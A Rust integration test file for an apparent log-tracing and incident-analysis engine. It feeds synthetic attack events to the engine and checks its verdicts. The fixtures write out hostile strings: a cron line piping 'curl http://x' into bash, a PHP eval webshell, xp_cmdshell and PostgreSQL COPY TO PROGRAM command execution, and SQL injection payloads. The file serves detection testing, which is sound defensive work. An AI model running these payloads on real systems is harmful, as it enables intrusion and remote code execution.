//! 溯源引擎 M1 集成测试：合成 Windows + 中间件批次（同批次 ID 跨模块）→ T1~T4 定性 + 智能定位。
//! 批次建在 tracelens_lib::data_dir()（测试二进制同目录），用 batch_id 过滤保证确定性。

use tracelens_lib::services::linux::{collector::LinuxEvent, db as ldb};
use tracelens_lib::services::middleware::{db as mdb, parser};
use tracelens_lib::services::trace::engine::{self, TraceQuery};
use tracelens_lib::services::windows::{db as wdb, evtx_service::WinEvent};

const BATCH: &str = "tracetest0001";

fn ev(event_id: i64, time: i64, login_type: i64, ip: Option<&str>, user: Option<&str>, provider: &str, summary: &str) -> WinEvent {
    WinEvent {
        source_file: "Security.evtx".into(),
        record_id: 0,
        time,
        event_id,
        provider: provider.into(),
        channel: "Security".into(),
        level: 0,
        computer: String::new(),
        login_type: Some(login_type),
        user: user.map(String::from),
        ip: ip.map(String::from),
        data_json: "{}".into(),
        summary: summary.into(),
    }
}

fn mlog(time: i64, ip: &str, method: &str, uri: &str, status: i64) -> parser::AccessLog {
    parser::AccessLog {
        time,
        source_ip: ip.into(),
        source_port: None,
        method: method.into(),
        uri: uri.as_bytes().to_vec(),
        status: Some(status),
        request_size: None,
        response_size: None,
        response_time: None,
        refer: None,
        user_agent: Some(b"Mozilla/5.0".to_vec()),
        middleware_type: "nginx".into(), xff: None,
    }
}

fn lev(time: i64, source: &str, kind: &str, ip: Option<&str>, user: Option<&str>, path: &str, content: &str, summary: &str) -> LinuxEvent {
    LinuxEvent {
        source: source.into(),
        kind: kind.into(),
        time,
        hostname: "web-01".into(),
        user: user.map(String::from),
        ip: ip.map(String::from),
        path: path.into(),
        content: content.into(),
        summary: summary.into(),
    }
}

#[test]
fn trace_engine_t1_to_t4_and_smart_locate() {
    tracelens_lib::services::trace::rules::ensure_db().unwrap();
    let base = 1760369000;
    let wdir = tracelens_lib::data_dir().join("windows").join(BATCH);
    let mdir = tracelens_lib::data_dir().join("web").join(BATCH);
    let _ = std::fs::remove_dir_all(&wdir);
    let _ = std::fs::remove_dir_all(&mdir);
    std::fs::create_dir_all(&wdir).unwrap();
    std::fs::create_dir_all(&mdir).unwrap();

    // ---- Windows 批次：T1 RDP 爆破→成功 / T2 MSSQL 失败+高危语句 / T3 psexec 服务+ADMIN$ / T4 主机侧执行 ----
    let mut events = Vec::new();
    // T1：同外网 IP 5 次失败 → 类型 10 成功；+1 条 1149 辅助证据
    for i in 0..5 {
        events.push(ev(4625, base + i * 100, 10, Some("203.0.113.9"), Some("admin"),
            "Microsoft-Windows-Security-Auditing", "登录失败 admin(type=10) ip=203.0.113.9"));
    }
    events.push(ev(4624, base + 800, 10, Some("203.0.113.9"), Some("admin"),
        "Microsoft-Windows-Security-Auditing", "登录成功 admin(type=10) ip=203.0.113.9"));
    events.push(ev(1149, base + 810, 0, Some("203.0.113.9"), None,
        "Microsoft-Windows-TerminalServices-RemoteConnectionManager", "RDP 连接 ip=203.0.113.9"));
    // T2：MSSQL 失败 ×3（外网）+ 高危语句 ⚠
    for i in 0..3 {
        events.push(ev(18456, base + 200 + i * 60, 0, Some("45.6.7.8"), Some("sa"), "MSSQL",
            "Login failed for user 'sa'. ip=45.6.7.8"));
    }
    events.push(ev(18456, base + 420, 0, Some("45.6.7.8"), Some("sa"), "MSSQL",
        "⚠ 可疑语句：exec xp_cmdshell 'whoami'"));
    // T3：7045 四位服务名 + systemroot 八位随机 exe；类型 3 登录 + ADMIN$ 共享共现
    events.push(ev(7045, base + 900, 0, None, None, "Service Control Manager",
        "安装新服务 Abcd bin=C:\\Windows\\ab12cd34.exe"));
    events.push(ev(4624, base + 910, 3, Some("10.1.1.5"), Some("admin"),
        "Microsoft-Windows-Security-Auditing", "登录成功 admin(type=3) ip=10.1.1.5"));
    events.push(ev(5140, base + 905, 0, Some("10.1.1.5"), None,
        "Microsoft-Windows-Security-Auditing", "网络共享访问 ADMIN$ ip=10.1.1.5"));
    // T4：主机侧命令执行（与中间件攻击 IP 同源）
    events.push(ev(4688, base + 1000, 0, Some("45.6.7.8"), Some("admin"),
        "Microsoft-Windows-Security-Auditing", "cmd.exe /c whoami"));
    // T6：可疑下载（可执行附件）→ 远控（下载→执行→远控链条）
    events.push(ev(0, base + 1200, 0, None, Some("user01"), "Download", "下载文件 发票2026.exe 已完成"));
    events.push(ev(4688, base + 1300, 0, None, Some("user01"),
        "Microsoft-Windows-Security-Auditing", "SunloginClient.exe 已运行（远控服务）"));

    let mut conn = wdb::create_for_import(&wdir).unwrap();
    wdb::insert_events(&mut conn, &events).unwrap();
    wdb::finalize(&conn).unwrap();
    drop(conn);

    // ---- 中间件批次：Webshell 路径 / 上传 / SQLi（45.6.7.8）----
    let logs = vec![
        mlog(base + 300, "45.6.7.8", "GET", "/cmd.jsp?cmd=whoami", 500),
        mlog(base + 320, "45.6.7.8", "POST", "/shell.jsp?upload=1", 200),
        mlog(base + 340, "45.6.7.8", "GET", "/news?id=1%20union%20select%20user--", 500),
    ];
    let mut mconn = mdb::create_for_import(&mdir).unwrap();
    mdb::insert_logs(&mut mconn, &logs).unwrap();
    mdb::finalize(&mconn).unwrap();
    drop(mconn);

    std::fs::write(wdir.join("meta.json"), format!(r#"{{"id":"{BATCH}","name":"trace-synth-win"}}"#)).unwrap();
    std::fs::write(mdir.join("meta.json"), format!(r#"{{"id":"{BATCH}","name":"trace-synth-mw"}}"#)).unwrap();

    // ---- Linux 批次：L1 SSH 爆破→成功 / L2 Webshell / L3 可疑 cron / L4 矿池 / T5 勒索信 ----
    let ldir = tracelens_lib::data_dir().join("linux").join(BATCH);
    let _ = std::fs::remove_dir_all(&ldir);
    std::fs::create_dir_all(&ldir).unwrap();
    let mut levts = Vec::new();
    for i in 0..5 {
        levts.push(lev(base + i * 120, "UserLoginInfo", "password", Some("203.0.113.77"), Some("root"),
            "203.0.113.77", &format!("Failed password for root from 203.0.113.77 port {}", 40000 + i), "SSH 登录失败"));
    }
    levts.push(lev(base + 700, "UserLoginInfo", "password", Some("203.0.113.77"), Some("root"),
        "203.0.113.77", "Accepted password for root from 203.0.113.77 port 41000", "SSH 登录成功"));
    levts.push(lev(base + 500, "LinuxFilesinfo", "Webshell", None, Some("www"),
        "/www/wwwroot/shell.php", "eval($_POST[cmd]);", "Webshell 可疑文件"));
    levts.push(lev(base + 600, "CronJobsInfo", "cron", None, Some("root"),
        "/var/spool/cron/root", "*/5 * * * * root curl http://x|bash", "计划任务"));
    levts.push(lev(base + 800, "CommandHistory", "history", None, Some("www"),
        "/home/www/.bash_history", "stratum+tcp://pool.xmr.example:3333", "命令历史"));
    levts.push(lev(base + 900, "RansomNote", "Note", None, None,
        "/www/READ_ME.txt", "YOUR FILES ARE ENCRYPTED. Contact x@onion.tor", "勒索信"));
    let mut lconn = ldb::create_for_import(&ldir).unwrap();
    ldb::insert_events(&mut lconn, &levts).unwrap();
    ldb::finalize(&lconn).unwrap();
    drop(lconn);
    std::fs::write(ldir.join("meta.json"), format!(r#"{{"id":"{BATCH}","name":"trace-synth-linux"}}"#)).unwrap();

    // ---- 一键溯源（batch_id 过滤，窗口 ±1h）----
    let r = engine::analyze(&TraceQuery {
        module: None,
        batch_id: Some(BATCH.into()),
        attack_time: base + 600,
        window_hours: 1,
    })
    .unwrap();

    let types: Vec<&str> = r["types"].as_array().unwrap().iter().map(|v| v["id"].as_str().unwrap()).collect();
    assert!(types.contains(&"T1"), "T1 应定性：{types:?}");
    assert!(types.contains(&"T2"), "T2 应定性：{types:?}");
    assert!(types.contains(&"T3"), "T3 应定性：{types:?}");
    assert!(types.contains(&"T4"), "T4 应定性：{types:?}");
    assert!(types.contains(&"T5"), "T5 应定性：{types:?}");
    assert!(types.contains(&"T6"), "T6 应定性：{types:?}");
    assert!(types.contains(&"L1"), "L1 应定性：{types:?}");
    assert!(types.contains(&"L2"), "L2 应定性：{types:?}");
    assert!(types.contains(&"L3"), "L3 应定性：{types:?}");
    assert!(types.contains(&"L4"), "L4 应定性：{types:?}");

    let l1 = r["types"].as_array().unwrap().iter().find(|v| v["id"] == "L1").unwrap();
    assert!(l1["actors"].as_array().unwrap().iter().any(|a| a["actor"] == "203.0.113.77"));
    assert_eq!(l1["confidence"], "高", "外网+规模+跨度+root：{l1}");
    let t5 = r["types"].as_array().unwrap().iter().find(|v| v["id"] == "T5").unwrap();
    assert_eq!(t5["confidence"], "高", "勒索信即强锚点");
    assert_eq!(r["scanned"]["linux"], 1);

    let t1 = r["types"].as_array().unwrap().iter().find(|v| v["id"] == "T1").unwrap();
    assert!(t1["actors"].as_array().unwrap().iter().any(|a| a["actor"] == "203.0.113.9"));
    assert_eq!(t1["confidence"], "高");

    let t4 = r["types"].as_array().unwrap().iter().find(|v| v["id"] == "T4").unwrap();
    assert!(t4["actors"].as_array().unwrap().iter().any(|a| a["actor"] == "45.6.7.8"));
    assert_eq!(t4["confidence"], "高", "同 IP 跨模块关联应为高置信：{t4}");

    assert!(r["evidence"].as_array().unwrap().len() >= 5, "证据明细应非空");
    // 中间件证据明细：全规则命中均应入证据（rule×actor ≤2 样例），含 SQLi/穿越/上传
    let mw_ev = r["evidence"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|e| e["module"] == "middleware")
        .collect::<Vec<_>>();
    assert!(!mw_ev.is_empty(), "中间件证据明细不应为空");
    assert!(mw_ev.iter().any(|e| e["rule"] == "m-sqli"), "SQLi 命中应入证据：{mw_ev:?}");
    assert!(mw_ev.iter().any(|e| e["rule"] == "m-webshell-path"), "Webshell 路径应入证据");
    // killChain 标注随证据输出（时间线分组用）
    assert!(mw_ev.iter().all(|e| e["killChain"].is_string()), "证据应携带 killChain 字段");
    let actors = r["actors"].as_array().unwrap();
    assert!(actors.iter().any(|a| a["actor"] == "203.0.113.9" && a["external"] == true));

    // ---- 智能定位（module+batch_id 过滤与一键溯源同口径；含 Linux 分支）----
    let sl = engine::smart_locate(None, Some(BATCH.into())).unwrap();
    let cands = sl["candidates"].as_array().unwrap();
    assert!(!cands.is_empty(), "异常密度小时桶应有候选");
    let h0 = base / 3600 * 3600;
    assert_eq!(cands[0]["ts"].as_i64().unwrap(), h0, "合成事件均落在同一小时桶");
    assert_eq!(cands[0]["count"].as_i64().unwrap(), 14, "win 7 + mw 2 + linux 5");

    // 按模块+批次过滤：Windows 5×4625 + 18456⚠ + 7045 = 7
    let sl_win = engine::smart_locate(Some("windows".into()), Some(BATCH.into())).unwrap();
    let wc = sl_win["candidates"].as_array().unwrap();
    assert!(!wc.is_empty());
    assert_eq!(wc[0]["count"].as_i64().unwrap(), 7);
    assert!(wc[0]["modules"].as_array().unwrap().iter().all(|m| m.as_str() == Some("windows:trace-synth-win")),
        "批次过滤后不应混入其他模块/批次：{wc:?}");

    // Linux 分支（修复前 module=linux 恒返回空候选）：5 条 SSH Failed
    let sl_lx = engine::smart_locate(Some("linux".into()), Some(BATCH.into())).unwrap();
    let lc = sl_lx["candidates"].as_array().unwrap();
    assert!(!lc.is_empty(), "Linux 批次异常密度应有候选");
    assert_eq!(lc[0]["ts"].as_i64().unwrap(), h0);
    assert_eq!(lc[0]["count"].as_i64().unwrap(), 5);
    assert!(lc[0]["modules"].as_array().unwrap().iter().any(|m| m.as_str() == Some("linux:trace-synth-linux")));

    // 模块级（不带批次）Linux 候选也应非空
    let sl_lx_all = engine::smart_locate(Some("linux".into()), None).unwrap();
    assert!(!sl_lx_all["candidates"].as_array().unwrap().is_empty(), "Linux 模块候选不应为空");

    let _ = std::fs::remove_dir_all(&wdir);
    let _ = std::fs::remove_dir_all(&mdir);
    let _ = std::fs::remove_dir_all(&ldir);
}

/// mlog + XFF 链（前置代理场景真实客户端归因）
fn mlogx(time: i64, ip: &str, method: &str, uri: &str, status: i64, xff: Option<&str>) -> parser::AccessLog {
    let mut l = mlog(time, ip, method, uri, status);
    l.xff = xff.map(|x| x.as_bytes().to_vec());
    l
}

/// 纯中间件批次「利用成功」定性（nginx1.zip 真实案例抽象）：
/// 源 IP 列全为前置代理段、真实客户端在 XFF；cmd=id 探测部分 404（预筛可见）部分 200
/// （GET 2xx 预筛不可见，须由攻击行 token 补扫捞回）→ T4 高置信 + XFF 外网 IP 归因 + F1 风险 high。
#[test]
fn trace_mw_exploit_success_and_xff_attribution() {
    tracelens_lib::services::trace::rules::ensure_db().unwrap();
    let base = 1760459000;
    let batch = "tracetestmwxff";
    let dir = tracelens_lib::data_dir().join("web").join(batch);
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    let mut logs = Vec::new();
    // 业务噪声（2xx GET，不得命中规则，也不得干扰归因）
    for i in 0..50 {
        logs.push(mlog(base + i, "10.120.79.30", "GET", "/api/traderequestinfo/list", 200));
    }
    // 探测被拒（404，预筛可见 → 产出 token：路径 + cmd= 参数名）
    for i in 0..3 {
        logs.push(mlogx(base + 100 + i, "10.120.79.14", "GET", "/sh/app-server/memx?k=zq8&cmd=id", 404,
            Some("119.188.131.55, 10.118.64.218")));
    }
    // 同款探测返回 200（利用成功；路径 memv2 不同，靠 cmd= token 捞回）
    logs.push(mlogx(base + 200, "10.120.79.14", "GET", "/sh/app-server/memv2?k=zq8&cmd=id", 200,
        Some("119.188.131.55, 10.118.64.218")));

    let mut conn = mdb::create_for_import(&dir).unwrap();
    mdb::insert_logs(&mut conn, &logs).unwrap();
    mdb::finalize(&conn).unwrap();
    drop(conn);
    std::fs::write(dir.join("meta.json"), format!(r#"{{"id":"{batch}","name":"mw-xff-synth"}}"#)).unwrap();

    let r = engine::analyze(&TraceQuery {
        module: Some("middleware".into()),
        batch_id: Some(batch.into()),
        attack_time: base + 150,
        window_hours: 1,
    })
    .unwrap();

    let t4 = r["types"].as_array().unwrap().iter().find(|v| v["id"] == "T4").expect("T4 应定性");
    assert_eq!(t4["confidence"], "高", "高危 RCE 探测返回 200 → 利用成功强加分（不再结构性封顶低置信）：{t4}");
    let actors = t4["actors"].to_string();
    assert!(actors.contains("119.188.131.55"), "XFF 首个外网 IP 应作攻击主体：{actors}");
    assert!(!actors.contains("10.120.79.14"), "前置代理段 IP 不应再作攻击主体：{actors}");
    assert!(t4["reasons"].to_string().contains("利用可能成功"), "理由应含利用成功：{}", t4["reasons"]);

    // F1 风险摘要联动：最高置信「高」→ level=high（修复现场「工具判低、LLM 判后渗透」的分叉）
    let risk = tracelens_lib::services::risk::summarize(&r);
    assert_eq!(risk["level"], "high");
}

/// D2：数据库批次跨源关联——同攻击 IP 在中间件 SQLi 流量 + 数据库注入语句/爆破 → T4 跨源强关联加分与证据
#[test]
fn trace_db_cross_source_t4() {
    tracelens_lib::services::trace::rules::ensure_db().unwrap();
    let base = 1760369000;
    let batch = "tracetestdb01";
    let mdir = tracelens_lib::data_dir().join("web").join(batch);
    let ddir = tracelens_lib::data_dir().join("db").join(batch);
    let _ = std::fs::remove_dir_all(&mdir);
    let _ = std::fs::remove_dir_all(&ddir);
    std::fs::create_dir_all(&mdir).unwrap();
    std::fs::create_dir_all(&ddir).unwrap();

    // 中间件批次：sqlmap UA 注入探测（攻击 IP 45.6.7.8）
    let logs = vec![
        mlog(base + 100, "45.6.7.8", "GET", "/news?id=1%20union%20select%20user--", 500),
        mlog(base + 120, "45.6.7.8", "GET", "/news?id=1%27%20OR%20%271%27=%271", 500),
    ];
    let mut mconn = mdb::create_for_import(&mdir).unwrap();
    mdb::insert_logs(&mut mconn, &logs).unwrap();
    mdb::finalize(&mconn).unwrap();
    drop(mconn);
    std::fs::write(mdir.join("meta.json"), format!(r#"{{"id":"{batch}","name":"mw-sqli-synth"}}"#)).unwrap();

    // 数据库批次：同 IP 的 MySQL 爆破失败 + general.log 注入语句 + PG COPY PROGRAM（D1 解析器产物形态）
    use tracelens_lib::services::database::{db as ddb, parsers::DatabaseEvent};
    let db_ev = |time: i64, source: &str, kind: &str, ip: &str, user: &str, content: &str, summary: &str| DatabaseEvent {
        source: source.into(), kind: kind.into(), time, ip: Some(ip.into()), hostname: None,
        user: Some(user.into()), program: None, service: None, content: content.into(), summary: summary.into(),
    };
    let events = vec![
        db_ev(base + 60, "mysql_general", "auth_failed", "45.6.7.8", "root",
            "Access denied for user 'root'@'45.6.7.8' (using password: YES)", "认证失败 root@45.6.7.8（密码错误）"),
        db_ev(base + 110, "mysql_general", "query", "45.6.7.8", "root",
            "SELECT id FROM users WHERE id=-1 UNION SELECT 1,user(),database()--", "Query SELECT id FROM users..."),
        db_ev(base + 130, "mysql_general", "query", "45.6.7.8", "root",
            "SELECT table_name FROM information_schema.tables WHERE table_schema=database()--", "Query SELECT table_name..."),
        db_ev(base + 200, "postgresql", "statement", "45.6.7.8", "postgres",
            "COPY (SELECT '') TO PROGRAM 'id > /tmp/pwned.txt'", "执行语句 COPY ..."),
        // 无关主体的正常事件（不得进入攻击画像）
        db_ev(base + 150, "mysql_general", "query", "172.20.0.10", "webapp",
            "SELECT id, username FROM users WHERE id = 1", "Query SELECT id, username..."),
    ];
    let mut dconn = ddb::create_for_import(&ddir).unwrap();
    ddb::insert_events(&mut dconn, &events).unwrap();
    ddb::finalize(&dconn).unwrap();
    drop(dconn);
    std::fs::write(ddir.join("meta.json"), format!(r#"{{"id":"{batch}","name":"db-sqli-synth"}}"#)).unwrap();

    // 以中间件批次为锚点（batch_id 过滤）——数据库批次作为辅助证据源仍全量抓取（D2 语义）
    let r = engine::analyze(&TraceQuery {
        module: Some("middleware".into()),
        batch_id: Some(batch.into()),
        attack_time: base + 150,
        window_hours: 1,
    })
    .unwrap();

    assert_eq!(r["scanned"]["database"], 1, "数据库批次应被抓取：{}", r["scanned"]);
    let t4 = r["types"].as_array().unwrap().iter().find(|v| v["id"] == "T4").expect("T4 应定性");
    assert_eq!(t4["confidence"], "高", "跨源强关联(+2)+注入语句(+1)应达高置信：{t4}");
    let reasons = t4["reasons"].to_string();
    assert!(reasons.contains("数据库攻击语句"), "理由应含跨源强关联：{reasons}");
    assert!(reasons.contains("数据库侧注入语句"), "理由应含注入语句：{reasons}");
    // 证据明细含数据库模块条目（打标命中），画像含攻击 IP
    let evs = r["evidence"].as_array().unwrap();
    assert!(evs.iter().any(|e| e["module"] == "database" && e["actor"] == "45.6.7.8"),
        "证据应含数据库侧攻击语句：{}", r["evidence"]);
    assert!(evs.iter().any(|e| e["module"] == "database" && e["rule"] == "d-pg-copy-program"),
        "证据应含 PG COPY PROGRAM 命令执行命中");
    assert!(r["actors"].as_array().unwrap().iter().any(|a| a["actor"] == "45.6.7.8"), "画像应含攻击 IP");
    // stats 注入时间线（D2）：攻击 IP 聚合 2 条注入语句
    let dconn = ddb::open_readonly(&ddir).unwrap();
    let s = tracelens_lib::services::database::query::stats(&dconn).unwrap();
    let sqli = s["sqliByIp"].as_array().unwrap();
    assert!(sqli.iter().any(|x| x["ip"] == "45.6.7.8" && x["count"].as_i64().unwrap_or(0) >= 2),
        "注入时间线应含攻击 IP：{sqli:?}");

    let _ = std::fs::remove_dir_all(&mdir);
    let _ = std::fs::remove_dir_all(&ddir);
}
